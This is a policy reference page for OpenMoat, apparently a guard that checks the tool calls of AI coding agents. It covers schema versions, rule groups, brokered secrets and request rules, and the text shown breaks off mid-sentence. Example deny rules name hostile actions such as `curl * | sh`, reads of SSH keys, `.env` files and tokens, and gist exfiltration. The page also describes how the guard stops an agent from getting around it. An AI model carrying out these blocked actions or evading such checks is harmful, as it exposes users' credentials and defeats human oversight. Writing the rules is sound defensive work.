# Policy reference (schema v1)

[README](../README.md) · [Docs index](README.md) · [openmoat.dev/docs](https://openmoat.dev/docs/)

> [!NOTE]
> **Read this when** you write or read a policy file: the schema, rule kinds, pattern syntax, evaluation order and the default policy.

**On this page:** [1. Shape](#1-shape) · [2. Rule groups](#2-rule-groups) · [3. Pattern syntax](#3-pattern-syntax) · [4. How a decision is made](#4-how-a-decision-is-made) · [5. Verdicts and what the host does](#5-verdicts-and-what-the-host-does) · [6. The default policy, in one table](#6-the-default-policy-in-one-table) · [7. Recipes](#7-recipes) · [8. The policy lock](#8-the-policy-lock) · [9. Host sandboxes (sandbox:)](#9-host-sandboxes-sandbox) · [10. Repository policy](#10-repository-policy)

A policy is a YAML document that tells OpenMoat what an agent may do. The installed
user policy lives at `~/.moat/policy.yaml` (or `$MOAT_HOME/policy.yaml`).
`openmoat init` writes the default; `openmoat policy lint` validates; `openmoat policy check`
explains a decision. A project can add rules of its own in `<project>/.moat/policy.yaml`
(§10).

A decision is not itself enforced by the operating system: `allow` means the host runs
the tool call with your permissions. Where a host sandbox (§9) or `openmoat run` applies,
the operating system also bounds what the call can reach ([SANDBOX.md](SANDBOX.md)).

## 1. Shape

```yaml
version: 1                          # required: the policy schema version (§1.1); only 1 exists

defaults:                           # verdict when no rule matches: allow, defer, review or deny
  "*": defer                        #   one verdict for everything, or a map per kind
  net: deny                         #   keys other than the ten kinds and "*" are accepted but never consulted
  fetch: defer                      #   unset, a fetch takes the `net` default
  web.search: allow                 #   only `defaults` decide a web search; unset, it takes "*"
  tool.unknown: defer               #   only `defaults` decide a tool the adapter cannot classify; unset, it takes "*"

deny:   [ <rule group>, … ]         # evaluated first; a match here is final
allow:  [ <rule group>, … ]         # evaluated second
review: [ <rule group>, … ]         # evaluated third: OpenMoat holds the call for the person to review
defer:  [ <rule group>, … ]         # evaluated fourth: the agent's own permission prompt decides

executables:                        # pin program names to absolute paths (enforced, see §8.1)
  git: ["/usr/bin/git", "/opt/homebrew/bin/git"]

sandbox:                            # optional: what the host sandboxes may read beyond the rules (§9)
  read_roots: ["/usr", "~/.cargo"]
  proxy_port: 18080                 # optional, opt-in: send host sandbox traffic through `openmoat proxy` (§9)
  proxy_allow_ech: false            # optional: let `openmoat proxy` forward encrypted server names (ECH) (§9)
  proxy_serve_without_credential: false  # optional: let `openmoat proxy` serve requests with no session credential (§9)
  env_allow: []                     # optional, your own policy only: variables `openmoat run` passes on under `require.run` (§9.3)
  package_min_release_age_days: 7   # optional: `openmoat run` keeps npm and uv off versions newer than this; 0 is off (§9.1)
  project_top: protected            # optional, your own policy only: `writable` opens the project's top without bubblewrap on Linux (§9.4)
  project_hook_off: refuse          # optional, your own policy only: `start` lets `openmoat run` start an agent whose project turns its hook off (§9.5)

secrets:    [ <secret>, … ]         # values OpenMoat keeps from the agent (§2.1)
requests:   [ <request rules>, … ]  # method and path rules for allowed hosts (§2.3)
requests_untrusted: refuse          # optional, your own policy only: `relay` passes what `openmoat proxy` cannot read (§2.3)

taint:                              # optional: more paths session taint protects (§4.1)
  protected_writes: ["**/deploy/**"]
  metadata_tools: []                # optional: more MCP tools whose results are metadata, not content (§4.1)
  defined_servers: []               # optional: MCP servers a configuration defines; the built-in metadata tools never belong to one (§4.1)
  provenance: true                  # optional, default true: taint follows written files (§4.1.1)

staging:                            # optional, since 0.17.0: when a session counts as collecting outside the project (§4.5)
  outside_reads: 25                 #   default 25; 0 turns this trigger off
  outside_folders: 2                #   default 2; 0 turns this trigger off
  ignore: ["~/code/**"]             #   reads that never count, beside the built-in caches

require_signed_repo_policy: false   # optional: trust a repository policy only when signed by a trusted key (§10)

require:                            # optional: the least protection level of each agent; below it every call is denied (§9.2)
  run: full-boundary                #   `openmoat run` starts only with its full boundary (§9.3)
  protection: hook-and-os-sandbox   #   every agent: hook-only or hook-and-os-sandbox
  agents:                           #   per agent, by host id, in place of `protection` for it
    gemini-cli: hook-only

unattended: defer                   # optional, default defer: `review` holds a defer when the agent asks no one (§5.4)

mcp:                                # optional: how `openmoat mcp proxy` treats a new server (§8)
  trust_first_sight: false          # optional, default false: pin its first tool listing unseen
  browser_open: fetch               # optional, default fetch: a browser MCP page open is a `fetch` (§4); `net` keeps it `net`
  flow_trusted: []                  # optional, since 0.16.0: servers whose results may reach other servers' acting tools unreviewed (§8)

check_diff:                         # optional, since 0.16.0: levels of `openmoat policy check-diff`'s content checks
  levels:                           #   rule id → deny, review or off (MERGE_CHECK.md, ADR-055)
    diff-ci-unpinned: off
```

`approval:` (`channel`, `remember`, `timeout_s`) and `scope:` (`project_roots`) are reserved:
they are accepted so older policy files stay valid, have no effect yet, and `openmoat policy lint`
says so. Approvals are made with `openmoat allow` (§8.2); the project root is the git root of the
call's working directory (§3.2).

`defer` (ADR-025) means OpenMoat neither objects nor approves: the agent's own permission
flow decides the call, exactly as it would without OpenMoat (§5). `review` means OpenMoat holds
the call for the person to review itself. The default policy defers what it does not know and keeps `review` for the
few calls whose effect outlives the sandbox or the session (§6).

`review:` was named `ask:` before 0.14.0, and the verdict `review` was `ask` (ADR-053). A policy,
repository policy or pack that still says `ask` is read as before; `openmoat policy lint`
warns about the old name, and `openmoat policy upgrade` renames it in the diff it shows
(a signed pack keeps its words, since rewriting it would break the signature). A file with
both `ask:` and `review:` is an error: move the rules of one into the other.

Unknown keys are rejected. Rule ids must be unique across all four lists and must
not be empty; a rule group must contain at least one pattern.

The file is YAML 1.2, read strictly (ADR-024): a key repeated in one mapping, a merge key
(`<<`) and a tag OpenMoat does not know (`!env`) are errors, only `true` and `false` are
booleans (`yes`, `no`, `on`, `off` are text), and anchors and aliases (`&paths`, `*paths`)
work as usual.

### 1.1 Schema version (`version:`) and `openmoat policy migrate`

`version:` is the policy schema version: the format the file is written in, not the
release that wrote it or the rules it holds (ADR-103). Version 1 is the only one, and every
policy, repository policy and pack any release wrote says `version: 1`. It is stable:

- a later release may add a key to version 1, always optional and with a default that
  keeps what an older file means (the keys above marked "since" came that way);
- a key, value or rule field of version 1 is never renamed, removed or given another
  meaning. A spelling version 1 once had stays readable: `ask` (§1 above);
- a change that cannot keep to that is a new schema version, shipped with a migration
  step for `openmoat policy migrate` and read beside the old one for at least one minor
  release.

The version is read before anything else, so the error says what to do:

| The file | The error starts | What to do |
|---|---|---|
| has no `version:` | `the policy has no version:` | add `version: 1` as its first key, or run `openmoat policy migrate` |
| names a newer version | `unsupported policy version 2: … written for policy schema version 2` | upgrade OpenMoat |
| names version 0 | `unsupported policy version 0` | set `version: 1`; `openmoat policy migrate` says so |
| has a key or value version 1 does not have | `policy parse error (policy schema version 1): unknown field …` | the field is named, with its line and column |

A policy that does not load decides nothing: every guard call is denied until it is fixed.

`openmoat policy migrate` rewrites a policy in the current schema, on its text, so
comments, order and every rule stay as written. It never adds a rule: new default rules
are `openmoat policy upgrade`'s. Within version 1 it adds `version: 1` to a file without
it and renames `ask` to `review`; later versions add their own steps.

```bash
openmoat policy migrate --dry-run                # what it would change, as a diff; changes nothing
openmoat policy migrate                          # the installed policy: shows the diff, asks, keeps
                                                 # policy.yaml.before-migrate, re-pins the lock
openmoat policy migrate --file .moat/policy.yaml # a repository policy, kept beside it the same way
```

Like the other commands that change what OpenMoat trusts, it applies a change only for a
person at a terminal, and never with an agent among its parent processes; the installed
policy is not rewritten over a drifted lock. A repository policy a person trusted needs
`openmoat trust` again once its file changes (§10).

#### JSON Schema for editors

Schema version 1 is also a JSON Schema (draft 2020-12), so an editor can complete keys
and flag a misspelt one as you type. There are two files, because a repository policy
accepts fewer keys than yours:

| File | For | `$id` |
|---|---|---|
| [`policy-v1.schema.json`](../crates/openmoat-core/policies/policy-v1.schema.json) | your policy, `~/.moat/policy.yaml` | `https://raw.githubusercontent.com/crocodile-labs/openmoat/main/crates/openmoat-core/policies/policy-v1.schema.json` |
| [`repo-policy-v1.schema.json`](../crates/openmoat-core/policies/repo-policy-v1.schema.json) | a repository policy, `<project>/.moat/policy.yaml` (§10), and a pack (§11) | `https://raw.githubusercontent.com/crocodile-labs/openmoat/main/crates/openmoat-core/policies/repo-policy-v1.schema.json` |

Editors that use the YAML language server (VS Code's YAML extension, Neovim, Zed, …) read
a first-line comment naming the schema:

```yaml
# yaml-language-server: $schema=https://raw.githubusercontent.com/crocodile-labs/openmoat/main/crates/openmoat-core/policies/policy-v1.schema.json
version: 1
```

OpenMoat ignores the comment, and neither `openmoat init` nor `openmoat policy upgrade`
writes it: the file is yours. Your installed policy is pinned by the lock (§8), so add
the line with `openmoat edit`, which re-pins it; written straight into the file, it is
drift, and every call is denied (`kernel-integrity`) until `openmoat doctor --accept`. For a repository policy, VS Code can map the file
instead, in the project's `.vscode/settings.json`:

```json
{
  "yaml.schemas": {
    "https://raw.githubusercontent.com/crocodile-labs/openmoat/main/crates/openmoat-core/policies/repo-policy-v1.schema.json": ".moat/policy.yaml"
  }
}
```

The URLs follow `main`, which only ever adds optional keys to version 1 (above); to
match the release you run, put its tag (`v<version>`) in place of `main`, from the first
release that has the files.

The schema checks the shape: keys, types, verdicts and the other fixed words, the old
`ask` marked deprecated. `openmoat policy lint` stays the check that counts. It also
checks what a schema of shapes does not say: patterns, unique rule ids, a rule group
with no pattern, and the rules between keys (`hook_only` on `deny` groups only, a
secret's `port` only with `plain_http`). One difference goes the other way: OpenMoat
reads a key with no value (`taint:` with every line under it commented out) as absent,
where the schema asks for a value. The schemas are written by hand and tested against
the policy model, the default policy, the packs and the examples on this page
(`crates/openmoat-core/tests/policy_schema/`).

## 2. Rule groups

```yaml
- id: secrets-paths                 # stable id; shown to the agent and stored in the audit log
  reason: secret material           # optional; prefixed to the explanation
  title: reading or changing your keys and credential files   # optional; heads the block message
  why: a key or token that leaves this machine cannot be taken back  # optional; one line
  fs.read:  ["~/.ssh/**", "**/.env"]
  fs.write: ["~/.ssh/**"]
  shell:    ["curl * | sh"]
  net:      ["*.evil.example"]
  fetch:    ["docs.rs"]
  env.read: ["*_TOKEN"]
  env.set:  ["PATH", "LD_PRELOAD"]
  mcp:      ["mcp__shell__*"]
```

A group matches when **any** of its patterns matches an atomic action of the same
kind. One tool call usually produces several atomic actions (see §4).

`title` and `why` (since 0.17.0, additive to schema v1, ADR-059) change no decision. When a `deny` or
`review` group with a `title` decides a call, the agent and its person read the block
message: `OpenMoat blocked: <title>` (`OpenMoat is holding this for you: <title>` for a
review), the call, the `moat: <verdict> [<rule>] — <reasons>` line, `why`, one next
step for the person and `openmoat why --last` ([USAGE.md](USAGE.md#a-call-is-denied)).
Without a title the agent gets the `moat:` line alone. Each is one line without control
characters, `title` at most 80 characters and `why` at most 160; `policy lint` rejects
anything else, and warns once naming the `deny` and `review` groups without a title. Every
`deny` and `review` group of the default policy has both, and `openmoat policy upgrade`
adds them to a policy made from an earlier default. A repository policy (§10) may write
them, but they are dropped when it is merged: only your own policy and your packs head the
message an agent reads.

A `deny` group may also say `hook_only: true` (additive to schema v1, ADR-034). The
hook applies it like any other deny rule: a shell command, file tool or MCP argument
that names one of its `fs.read` or `fs.write` paths is denied. The host sandboxes and
`openmoat run` leave those paths out and treat them as the other rules say, so a program a
sandboxed command runs can still open them. The default policy uses it for
`build-credentials` (§6): `mvn` and `gradle` must read their settings inside the
sandbox; and for `agent-folders`, whose `.github` a clone or an install inside the
sandbox must be able to create; for `managed-settings`, whose system folders the sandboxes grant no write to anyway; and for `kerberos-tickets`, whose glob inside the temp folder the host sandboxes cannot deny (`openmoat run` applies it in its own). `agent-credentials` is not `hook_only` since 0.16.0 (ADR-054): every
sandbox denies the agents' logins to the commands they run, and `openmoat run` keeps the
login of the agent it starts ([SANDBOX.md](SANDBOX.md)); set `hook_only: true` on it to
let sandboxed commands use another agent's login. `policy lint` rejects `hook_only` on an `allow`, `review` or `defer` group, with
`net` or `fetch` patterns (sandboxed commands would reach hosts the hook denies), and on
a group without `fs.read` or `fs.write`; `policy compile` lists such groups under
`decide-only`.

| Kind | Matched against | Pattern language |
|---|---|---|
| `shell` | the normalised argument vector of a command, and of every pipeline suffix | token sequence (§3.1) |
| `fs.read`, `fs.write` | the canonical absolute path | glob (§3.2) |
| `net` | the host name only (no scheme, port or path), lowercase; also matches `fetch` actions | glob, case-insensitive |
| `fetch` | the host of a URL a host's own fetch tool reads (Claude Code `WebFetch`), as for `net` | glob, case-insensitive |
| `web.search` | a query a host's own search tool sends to the host's search provider (Claude Code and Cursor `WebSearch`); the agent chooses the words, not the host | none: no rule group lists it, so `defaults.web.search` (else `"*"`) decides it, and session taint (§4.1) tightens it |
| `tool.unknown` | a host tool the adapter does not map (a pi or OpenClaw extension's, a Gemini CLI subagent's, an unknown Cursor `preToolUse` tool that names no path key OpenMoat reads) | none: `defaults.tool.unknown` (else `"*"`) decides it, and session taint (§4.1) tightens it; `openmoat allow` cannot approve it. What the tool's arguments name is decided with it (§6, "Tools an adapter does not map"), so a path, URL or command among them is checked by its own rules |
| `env.read`, `env.set` | the variable name | glob |
| `mcp` | the full MCP tool name `mcp__<server>__<tool>` | glob |

### 2.1 Brokered secrets (`secrets:`)

```yaml
secrets:
  - id: gh                          # lowercase letters, digits, `-`; unique
    host: api.github.com            # one host, exact: lowercase DNS name or IPv4, no pattern or port
    header: Authorization           # the request header the value goes in
    source: { env: GITHUB_TOKEN }   # or { file: ~/.config/moat/gh } or { keychain: { service: moat, account: gh } }
    plain_http: false               # optional; true also injects into plain-HTTP (clear-text) requests
    port: 8080                      # optional, with plain_http only: the port those requests go to (default 80)
    tls: terminate                  # optional; inside `openmoat run`, decrypt HTTPS to the host and inject there
    allow:                          # optional, with tls or plain_http: the only requests that get the value
      - GET /repos/**
      - POST /repos/*/*/issues
```

`openmoat secret add gh` adds exactly this entry, shows the diff and asks, then re-pins and
runs `openmoat sandbox sync`. When no deny rule covers the source yet (an `env` name the
policy does not deny, a `file` outside the secret paths), it also adds one, first in
`deny:` and in the same diff: `secret-<id>` with an `env.read` or `fs.read` of the
source, so the agent cannot read the value it brokers. For another secret: `openmoat secret add <id> --host <host>
[--header <name>] (--env NAME | --file PATH)`; the header defaults to `Authorization`.
`--tls-terminate` sets `tls: terminate` and `--allow 'METHOD /path'` (repeatable, needs
`--tls-terminate`) adds a rule; with `--tls-terminate` it then offers to make the proxy CA
(below) when none covers the host.

A brokered secret is kept by OpenMoat, not by the agent (ADR-020). The agent holds the
placeholder `moat-secret:<id>:placeholder` instead of the value. `openmoat proxy` reads the
value from `source` and is the only OpenMoat component that uses it (Claude Code's
sandbox can broker it too, below).

- **`source`.** `file` is absolute or under `~/`; the value is its contents without the
  trailing newline. `env` is a variable of the `openmoat proxy` process. `keychain` is an item
  in the operating system's keychain. `command` (preview) is a program `openmoat proxy`
  runs for a short-lived value and runs again before the value expires (§2.2).
- **`header`** must be an HTTP header name. Headers that frame the request or the
  connection (`Host`, `Content-Length`, `Transfer-Encoding`, `Connection`, `Proxy-*`, …)
  are refused. Two secrets cannot set the same header for the same host.
- **`plain_http`** is off unless set. A plain-HTTP request carries the value in clear text,
  readable by anyone on the network path, so OpenMoat injects into one only for a secret
  that says `plain_http: true`. The answer to such a request is searched for the value,
  and the connection closes before it would reach the agent (`proxy-secret`).
- **`port`** (1 to 65535, an integer) is the one port of the plain-HTTP requests that get
  the value; without it, 80. It needs `plain_http: true`, and a policy that sets it
  without, or sets 0, does not load.
- **`tls: terminate`** (off unless set) makes `openmoat run`'s proxy decrypt every
  CONNECT to `host` with a leaf its own CA signs, read each request, put the value in and
  open its own TLS to the host, verified against the system's roots
  ([ADR-043](adr/ADR-043-tls-termination-for-brokered-secrets.md)). `host` must be a DNS
  name. It needs the proxy CA: `openmoat proxy ca init` (person-only, asks first) makes
  one that can sign for the terminated hosts only (X.509 name constraints; names under
  them included), keeps its key in `~/.moat/proxy-ca/` (owner-only, `kernel-self`) and
  pins both files in the lock. `openmoat run` refuses to start when no pinned CA covers
  every terminated host today, and gives the agent's clients the CA through
  `NODE_EXTRA_CA_CERTS` and a bundle with the system's roots in `SSL_CERT_FILE`,
  `REQUESTS_CA_BUNDLE`, `PIP_CERT`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO` and
  `CARGO_HTTP_CAINFO`, files in the run's temp directory. Nothing outside the run trusts
  it. The standalone `openmoat proxy` and the host sandboxes do not decrypt.
- **`allow`** lists the only requests that may receive the value, `METHOD /path` each:
  - the method in capitals, compared exactly (`GET` does not cover `HEAD`); `TRACE`,
    `TRACK` and `CONNECT` cannot be named;
  - the path in `/`-separated segments, each a literal (letters, digits and
    `-._~!$&'()+,=:@`, written decoded), `*` (exactly one non-empty segment) or `**`
    (any number of segments, none included); a trailing `/` is a segment of its own;
    the query is not matched;
  - at most 64 rules, and it needs `tls: terminate` or `plain_http: true`, where the
    proxy reads requests; a policy that sets it otherwise does not load.

  Every request that would get the value is checked, with or without the placeholder
  in it. One the rules do not name is refused with `403` before anything is sent
  upstream (`proxy-secret-route`; the row names the method, never the path). So is a
  path the server could read as another: each segment is percent-decoded once, and a
  `.` or `..` segment in any spelling, a segment that decodes to `/`, `\`, `%`, `;` or
  a control byte, a raw `;`, an empty segment (`//`), a `\`, a `#`, a byte outside
  visible ASCII and invalid UTF-8 are refused. A request with a method override (the
  `X-HTTP-Method-Override`, `X-HTTP-Method` or `X-Method-Override` header, or a `_method`
  query parameter) is refused too. Claude Code's own broker is not given a secret with
  rules.
- **Never wider.** A secret opens nothing: its host still needs a `net` or `fetch` allow
  rule, or the proxy refuses it.
- **Lint.** `openmoat policy lint` warns in five cases (the fifth: `tls: terminate` for a
  loopback host, which the proxy never connects to, so the secret is never injected):
  - no allow rule names the host;
  - no deny rule covers a `file` source (`fs.read`) or an `env` source (`env.read`), so
    the agent could read the value itself;
  - `plain_http: true` is set for a host that is not loopback (`localhost`, `*.localhost`,
    `127.0.0.0/8`);
  - `plain_http: true` is set for a loopback host: the proxy never connects to a loopback
    address, so the secret is never injected.

What the proxy does with them:

- **Injection, plain HTTP with `plain_http: true` only.** In a plain-HTTP request to
  `host` on the secret's port (`port`, or 80), every `header` line has the placeholder
  replaced by the value. A request to another port of `host` keeps the placeholder, and
  its audit row says ``secret `<id>` not injected: it goes to port <port> only``. When
  the request has no such header, `header: <value>` is added. The placeholder elsewhere
  (the path, other headers) is left as it is. The value then crosses the network in clear
  text.
- **Without `plain_http`** the request is forwarded unchanged, still carrying the
  placeholder, and the server rejects it. The audit row says
  ``secret `<id>` not injected``.
- **HTTPS (CONNECT)** to a host whose secret says `tls: terminate`, inside `openmoat
  run`: one request per tunnel, read in the clear (origin form; `Host` must name the
  tunnel's host and port; HTTP/1.1 only, ALPN `http/1.1`), checked by the leak check
  and the `allow` rules, given the value in its header as above, and forwarded over the
  proxy's own TLS to the host (`proxy-tls` when its certificate does not verify).
  `Accept-Encoding` becomes `identity`, and the answer is searched for every brokered
  value before the client gets it: it stops before one (`proxy-secret`), and an answer
  the proxy cannot search (a content coding other than `identity`, a protocol switch)
  is refused with `502`. Each request gets its own audit row, `https://host:port`.
- **HTTPS (CONNECT)** anywhere else is not decrypted, so a request there carries the
  placeholder and the server rejects it.
- **Leak blocking.** The proxy refuses a request to any other host that carries the
  placeholder or the value, in its head or plain-HTTP body (`proxy-secret`, §5.1).
  `openmoat guard` already denies the call that would send it (`placeholder-egress`, §6): a
  placeholder (`moat-secret:<id>:placeholder`, any letter case) in a fetch or network
  tool's URL, an MCP URL argument, a web search, or the arguments of a command that
  connects to a host, when the destination is not `host`. A placeholder whose id the
  policy does not broker belongs to no host, so it is denied wherever it goes.
- **Audit masking.** A value of 8 bytes or more is replaced by `[redacted]` wherever it
  occurs in an audit row the proxy records, and in the row of a call `openmoat guard`
  decides when its source is a `file` or `env` the guard can read (ARCHITECTURE.md §7).

`openmoat proxy` reads every source at start-up and refuses to start (exit 64) if one cannot
be read or holds a control character. It prints each secret's id, host, header and
placeholder, which is what to give the agent (for example
`GITHUB_TOKEN=moat-secret:gh:placeholder`), and never the value. A keychain source uses
`/usr/bin/security` on macOS and `/usr/bin/secret-tool` (libsecret) on Linux. Keychain
sources are not supported on Windows yet.

Claude Code's sandbox can also broker them itself, inside HTTPS. `openmoat sandbox sync`
writes each secret with an `env` or `file` source whose host a `net` allow rule names
as a Claude Code `mask` entry for that one host, and turns on Claude Code's
`network.tlsTerminate`, which masking needs. Sandboxed commands then see Claude Code's
own placeholder in that variable or file, and Claude Code's proxy sends the value to the
host. The value is read by Claude Code from the same source, not by `openmoat proxy`. A
secret Claude Code cannot mask (a `keychain` or `command` source, a host outside `net`
allow, or a `plain_http: true` secret, which goes to one port only, `port` or 80, while Claude
Code's broker would inject it on every port of the host) is left to `openmoat proxy`
as above, and OpenMoat never sets Claude Code's `allowPlaintextInject`; on
macOS a `file` source is denied rather than masked. `openmoat sandbox show` and
`openmoat doctor` list what Claude Code does with each secret ([SANDBOX.md](SANDBOX.md#host-sandboxes-standard-tier)).

### 2.2 Short-lived values from a program (`source: command`, preview)

A token that lives for minutes is worth little once its time is up. A `command` source
names a program you chose that prints such a token; `openmoat proxy` runs it, uses the
value for at most `lifetime`, and runs it again before the value ends
([ADR-087](adr/ADR-087-short-lived-brokered-credentials.md)). This example uses
HashiCorp Vault's CLI, one program file, to make a child token that lives 15 minutes; it
is an example only, so check your tool's own command and the header its API expects:

```yaml
secrets:
  - id: vault
    host: vault.example.com
    header: X-Vault-Token
    tls: terminate
    source:
      command:
        run: ["/usr/local/bin/vault", "token", "create", "-address=https://vault.example.com",
              "-ttl=15m", "-field=token"]
        lifetime: 15m          # 1m to 12h: the longest one value is used
        refresh_before: 3m     # optional; a fifth of lifetime when unset (at least 10s)
        home: user             # its own login is in ~/.vault-token
```

The agent sends `X-Vault-Token: moat-secret:vault:placeholder`; the proxy puts the token
in place of the placeholder. Installed by an administrator (`sudo install vault
/usr/local/bin/`), `/usr/local/bin/vault` and every folder above it belong to root, so
no rule is needed. Installed with Homebrew under `/opt/homebrew`, which is yours, it needs
a deny rule for that whole folder (`realpath` shows where the link in `/opt/homebrew/bin`
leads), which also stops the agent installing with Homebrew:

```yaml
deny:
  - id: credential-programs     # the agent must not be able to change the program
    fs.write: ["/opt/homebrew/**"]
```

**Why not `gcloud`.** Google Cloud's `gcloud` is a shell script that starts Python, and
Python then loads the SDK's modules, and with `CLOUDSDK_PYTHON` an interpreter, from
folders you can write. Only the script and its interpreter are pinned, so the agent could
change the code that runs; and under Homebrew the SDK's folders sit in `/opt/homebrew`,
which is yours. Use a tool that is one program file, or point `run` at such a program
that an administrator installed.

- **`run`** is the program and its arguments, run without a shell. The program is an
  absolute path or starts with `~/`; a bare name, a path with `.` or `..`, and a path
  under `/tmp`, `/var/tmp` or `/dev/shm` do not load.
- **Who can change the program.** It runs as you, outside every sandbox, so the agent must
  not be able to change it. `openmoat proxy` runs it only when the path in `run`, the file
  it resolves to, and every folder above that file up to your home are each covered by a
  deny `fs.write` rule of your own policy (a folder with everything in it, as
  `/opt/homebrew/**` covers; a repository policy's rules never count, since the agent
  can write one), or
  only an administrator can change them (on macOS and Linux: they belong to root and no
  group or other user may write them, as `/usr/bin` does). Otherwise it refuses to start
  and names the rule to add; `openmoat policy lint` warns when no rule covers the program.
  The default policy only asks before writes to `/opt/homebrew/bin` and `~/.local/bin`
  (`persistence`), which is not enough.
- **Not in the project.** A deny rule counts only outside the folders a sandbox lets the
  agent write: the project, and under `openmoat run` its temp folder and `--write`
  folders. Linux's Landlock cannot keep a file from the agent inside a folder it may
  write, so a program there must be one only an administrator can change.
- **Scripts.** A program whose first line is `#!` is a script: the interpreter that line
  names must pass the same check, must not be a script itself, and is pinned too.
  `#!/usr/bin/env …` is refused, since `env` looks the interpreter up in a search path.
- **Not pinned: what the program loads.** Only the program file and a script's
  interpreter are checked and pinned. Libraries, modules and plug-ins it loads, and files
  it reads (its configuration, such as `~/.aws/config`, `~/.config/gcloud`), are not: keep
  them from the agent with deny `fs.write` rules, or choose a program that is one file.
  The default `secrets-paths` rule denies writes to those two folders and `~/.vault-token`.
- **Pinned.** At start the proxy reads the program once, takes the SHA-256 of what it
  read and runs a private copy of those bytes from `secret-programs/` in OpenMoat's state
  folder, never the file at the path. Before every run it checks the copy, the program
  and the interpreter: if any changed, it is not run, and the value is not renewed.
  After you update the tool, restart `openmoat proxy` (or `openmoat run`). A program
  that looks for its own files beside the running executable, rather than beside the
  path in `run`, does not find them.
- **Where it starts.** In `/` (on Windows the Windows folder), never in the proxy's own
  folder: that is your project, where the agent writes, and a tool reads `.git`, tool
  shims and per-folder configuration from the folder it runs in.
- **`home`** (optional) is the `HOME` the program gets:
  - unset (`private`): an empty folder of its own, `secret-homes/<id>` in OpenMoat's state
    folder, which only you can open and the agent cannot write. The program reads none of
    your dotfiles, and none the agent planted in your home. Use this when the program
    takes everything it needs as arguments.
  - `home: user`: your home. For a tool that keeps its login there (`~/.vault-token`,
    `~/.config/<tool>`). The program then reads files in your home, so keep the ones it
    reads from the agent with deny `fs.write` rules too.
- **How it runs.** No input, no terminal (its own process group, which is ended with
  everything in it when the run ends, on macOS and Linux), a time limit of 30 seconds, at most 64 KiB of output, its error output dropped, and a bare environment:
  `HOME` (above), `PATH` (`/usr/bin:/bin:/usr/sbin:/sbin` only, never the program's own folder), `USER`,
  `LOGNAME`, `LANG`, `LC_ALL`, `TMPDIR` and `TZ` (on Windows `SystemRoot`, the profile
  folders and `TEMP`). Pass anything else, such as a profile name, as an argument.
- **What it prints.** The value alone (one line), or JSON:
  `{"value": "…", "expires_in": 3599}` or `{"value": "…", "expires_at": 1767225600}`
  (Unix seconds). The value is used until the earlier of `lifetime` and that expiry; an
  answer that expires in less than 10 seconds is refused. An empty value, a control
  character, other JSON keys, more than one line or non-UTF-8 output are refused.
- **When it runs again.** Before the value's own end: `refresh_before` ahead of it, or a
  fifth of the value's lifetime ahead when that is shorter (a token that says it lives an
  hour, from a source with `lifetime: 12h`, is renewed 12 minutes before its hour is up),
  and never less than a minute ahead. A program that answered is not run again within a
  minute. Each secret is renewed on its own thread, so a slow program does not delay
  another.
- **When it fails.** At start, `openmoat proxy` does not start (exit 64), as for any
  source. Later, the proxy says so on its standard error (the secret's id and the
  reason, never the output) and runs it again every 15 seconds. Until the old value
  expires, it is still used; after that, a request that would get it is refused before
  anything is sent, with rule `proxy-secret-expired` in the audit log. A stale value is
  never sent.
- **Where it runs.** Only in `openmoat proxy` (and the proxy of `openmoat run`).
  `openmoat guard` never runs it and does not mask its value (no file of values is
  written for it to read; [LIMITS.md](LIMITS.md)); audit delivery refuses a
  `command` source; Claude Code's broker is never given it (`openmoat sandbox show`
  lists it as handled by `openmoat proxy`). A repository policy or a pack cannot add any
  secret.
- **Masking.** Every value it gave (the last five) is masked in the proxy's audit rows,
  and the leak and echo checks look for the value it replaced too.

### 2.3 Request rules for allowed hosts (`requests:`)

An allowed host can receive data: `registries` allows `api.github.com` for `git`, `gh` and
the agents' GitHub tools, and with it `POST /gists`, which publishes what it is sent.
`requests:` lists method and path rules for one host each (ADR-062). They only narrow what
`net` and `fetch` allow; they never open a host.

```yaml
requests:
  - id: exfil-gists               # lowercase letters, digits and `-`
    host: api.github.com          # one lowercase DNS name: no address, port or pattern
    hook_only: true               # optional: the hook holds the rules, the proxy does not
    deny: ["POST /gists", "PATCH /gists/**", "POST /gists/*/comments"]
  - id: github-api                # with a proxy CA: the proxy holds it too
    host: api.github.com
    allow: ["GET /**", "HEAD /**", "POST /repos/*/*/issues", "POST /repos/*/*/pulls"]

requests_untrusted: refuse        # optional, your own policy only: or `relay` (below)
```

- **Rules** are written as a secret's `allow` rules (§2.1): `METHOD /path`, the method in
  capitals, segments literal, `*` (one) or `**` (any number); `TRACE`, `TRACK` and
  `CONNECT` are refused; at most 64 per list. `deny` is tried first and wins over every
  `allow`, a secret's included. With an `allow` list, a request no `allow` rule of the
  host's entries names is refused; with only `deny`, everything else passes. A deny rule
  matches the method and the path in any letter case and with or without a trailing `/`
  (`post /Gists/` is `POST /gists`); an allow rule matches as written. A path the server
  could read as another (`..` in any spelling, `%2f`, `;`, `//`) and a request that asks for
  another method (`X-HTTP-Method-Override` and the like, a `_method` parameter) are refused
  whatever the rules say. Several entries may name one host; their rules add up.
- **In the hook**, every entry applies. The hook reads the requests a command will send:
  `curl` (`-X`/`--request`, data and form options imply `POST`, `-T` `PUT`, `-I` `HEAD`,
  `-G`), `wget` (`--method`, `--post-data`, `--post-file`), HTTPie and `xh` (`[METHOD] URL
  [ITEM …]`), `gh api` (`-X`, fields imply `POST`, `--hostname`) and `gh gist create`,
  `edit`, `delete`, `list`, `view`, through every wrapper the classifier unwraps
  (`sudo`, `sh -c`, …); a fetch tool's URL is a `GET`. A request the rules refuse is
  denied (`request-rule`). One the hook cannot read in full, where a rule could refuse it,
  needs review (`request-rule`): a URL, host or method made at run time (`curl -d @f
  "$URL"`), a curl URL glob, options from a file (`curl -K`, `wget -i`, `wget -e`,
  `wget --config`), `curl --next` and `--request-target`, a request curl may send to
  another host than its URL (`--connect-to`, `--resolve`, a `Host:` header), a variable
  that moves the client's configuration file or gh's host (`HOME`, `CURL_HOME`,
  `XDG_CONFIG_HOME`, `WGETRC`, `GH_HOST`), a `gh alias set` or `gh alias import` that
  runs `gh api` or `gh gist`, inline interpreter code (`python3 -c`, `node -e`, …) that
  writes the host's URL with a word that marks a write (`post`, `data=`, `method`), and
  an HTTPie, `xh` or `curlie` request with no method or data and no `--ignore-stdin`,
  which may send standard input as a `POST` body. `gh api --hostname` is read as gh
  reads it (`GITHUB.COM` and names under github.com are api.github.com). Other `gh` commands (`gh pr create`, `gh issue list`) choose
  their own requests, which the command does not show, and are not read; nor is a script
  or a program that builds its own request.
- **At the proxy**, an entry without `hook_only` is held inside HTTPS: the proxy terminates
